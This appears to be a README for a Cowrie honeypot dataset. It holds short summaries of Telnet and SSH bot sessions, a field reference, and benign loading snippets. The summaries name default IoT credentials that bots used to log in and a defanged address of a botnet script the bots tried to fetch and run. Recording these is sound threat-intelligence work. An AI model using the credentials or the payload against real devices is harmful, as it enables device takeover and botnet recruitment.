- **2026-12-08 12:49 UTC** · 14.57.184.75 (Seongnam-si (Buljeong-ro), South Korea) · 9 commands (and 86 other sessions): The attacker logged in over Telnet with the default username and password admin/admin, then tried a series of commands (sh, shell, enable, system) to get a working shell. They checked for BusyBox and tried to download a script from hxxp://185.236.25[.]206/twget.sh and run it immediately, but the download failed. This pattern is typical of automated IoT malware trying to recruit the device into a botnet. No files were successfully saved and no accounts were changed.
- **2026-12-08 10:39 UTC** · 14.57.184.75 (Seongnam-si (Buljeong-ro), South Korea) · 9 commands (and 1 other session): The attacker logged in over Telnet as root using the password vizxv, then tried several shell commands and checked whether BusyBox was present by running it with the marker LUL. They next tried to download and immediately run a script from hxxp://185.236.25[.]206/twget.sh, but that download failed. This pattern matches a Mirai-style attempt to recruit the device into a botnet rather than mining or simple reconnaissance. No new accounts or SSH keys were added, and the payload never ran.
- **2026-12-08 09:17 UTC** · 106.75.224.165 (Beijing, China) · 0 commands: An attacker in Beijing connected over SSH with a Go client and logged in as root using the password ubuntu. They uploaded a file named sshd and did not run any commands in this capture. That upload was most likely meant to plant a malicious SSH-related program so they could keep access, but the session only shows the file being uploaded, not used.
- **2026-12-08 09:07 UTC** · 182.220.156.182 (Yongsan-dong (Hangang-daero), South Korea) · 5 commands: The attacker logged in over Telnet with the weak default credentials user and 123456, then tried enable, system, shell, and sh to get a command shell on what looks like a router or other embedded device. They next ran /bin/busybox with the argument Tsunami, a common check used by the Tsunami (Kaiten) IoT botnet to see whether the device is a compatible Linux target or already infected. They did not upload files, download anything, or create accounts in this short session; the goal was most likely to recruit the device into that botnet. The connection came from Yongsan-dong in South Korea.
- **2026-12-08 08:27 UTC** · 187.190.21.175 (Puebla City, Mexico) · 61 commands: An attacker in Puebla City, Mexico logged in over Telnet with the default account supportadmin and supportadmin, then tried several commands to reach a real Linux shell and confirm BusyBox was available. They renamed the device PBOC and created a hidden file named .b in many system folders, trying to run each one, which is a typical search for a writable place to drop malware. They also wrote and repeatedly ran a small script named .k that kills programs whose files have already been deleted, a common way botnets clear out rival infections. Several downloads were recorded afterward, mostly empty files plus one different file, so this looks like an attempt to recruit the device into a botnet rather than a completed install.
- **2026-12-08 06:48 UTC** · 179.243.199.162 (Santo André, Brazil) · 9 commands (and 1 other session): The attacker logged in over Telnet as root using the password hi3518, a credential often used on cheap cameras and similar embedded devices, from Santo André, Brazil. They tried a series of shell commands (sh, shell, enable, system, and ping) to get a working command prompt, then checked that BusyBox was present and that it could download files. They attempted to fetch and immediately run a script from hxxp://185.236.25[.]206/twget.sh, which is typical of trying to recruit the device into a botnet. No files were left on the device and no extra accounts or SSH keys were added in this session.
- **2026-12-08 06:42 UTC** · 188.166.69.53 (Amsterdam, The Netherlands) · 4 commands (and 1 other session): The attacker logged in over Telnet from Amsterdam with the username admin and a blank password, using a single attempt. After getting in, they typed enable, linuxshell, system, and shell, which looks like an attempt to break out of a network-device menu into a full system or Linux shell. Nothing was uploaded or downloaded, and no new accounts or SSH keys were added. They were most likely probing a poorly secured router or similar device for a way to run commands and take further control.
- **2026-12-08 00:43 UTC** · 188.166.69.53 (Amsterdam, The Netherlands) · 5 commands: The attacker logged in over Telnet as root using the well-known default password xc3511, which is commonly left on cheap cameras and DVRs. After getting in, they only typed enable, linuxshell, system, shell, and sh, trying to break out of a limited device menu into a real Linux command shell. Nothing was downloaded or uploaded, and no new accounts or keys were added. They were most likely probing whether this device could be taken over for later abuse, such as joining a botnet, but the session stopped at those shell attempts.
- **2026-12-07 21:36 UTC** · 36.140.114.248 (Guangzhou, China) · 0 commands: The attacker, connecting from Guangzhou, China with a Go SSH client, logged in once as root using the password www. They then uploaded a file named sshd but did not run any commands or start it in this session. That name matches the real SSH service, so they were most likely trying to plant a fake or replacement program to keep access or recruit the device, rather than just looking around.

## Fields in sessions.jsonl

Times are UTC (ISO 8601). Fields that don't apply to a session are left out. Text longer than 2,000 characters was cut by the pipeline; the raw Cowrie logs in the S3 bucket have everything.

| Field | Meaning |
| --- | --- |
| `session_id` | Cowrie's session ID |
| `start_time`, `end_time`, `duration` | When the connection opened and closed; duration in seconds |
| `sensor_region`, `sensor_id` | Which sensor (AWS region, EC2 instance) was attacked |
| `protocol`, `dst_port` | `ssh` or `telnet`, and the sensor port the bot connected to |
| `src_ip`, `country`, `country_code`, `city`, `lat`, `lon` | The attacker's IP address and its DB-IP Lite location |
| `client_version` | SSH client version string |
| `login_attempts`, `login_success`, `username`, `password` | Number of logins tried; the credentials that got in, if any |
| `command_count` | Commands typed at the fake shell |
| `downloads` | Files fetched or uploaded: `url` or `filename`, and `shasum` (SHA-256) |
| `summary`, `summary_status`, `summary_model`, `summary_cached` | Grok's summary; `summary_cached` means it was reused from a session with the same commands and files |
| `events` | The transcript, in order: `ts`, `kind` and the event's fields |

| Event `kind` | Fields |
| --- | --- |
| `connect` | `src_port`, `dst_port`, `protocol` |
| `client_version` | `version` |
| `login_failed`, `login_success` | `username`, `password` |
| `command` | `input`: the line typed |
| `download`, `upload` | `url` or `filename`, `shasum`, `outfile` |
| `download_failed` | `url` |
| `tcpip_request` | `dst_ip`, `dst_port`: where the bot asked to tunnel to |
| `closed` | `duration` or `duration_ms` |

Load it in Python:

```python
import pandas as pd

sessions = pd.read_json("data/sessions.jsonl", lines=True)
events = pd.json_normalize(sessions.to_dict("records"), "events", ["session_id", "src_ip", "country"])
events[events.kind == "command"].input.value_counts().head(20)
```

Or with [jq](https://jqlang.org/), every command one IP address ran:

```sh
jq -r 'select(.src_ip == "203.0.113.9") | .events[] | select(.kind == "command") | .input' data/sessions.jsonl
```
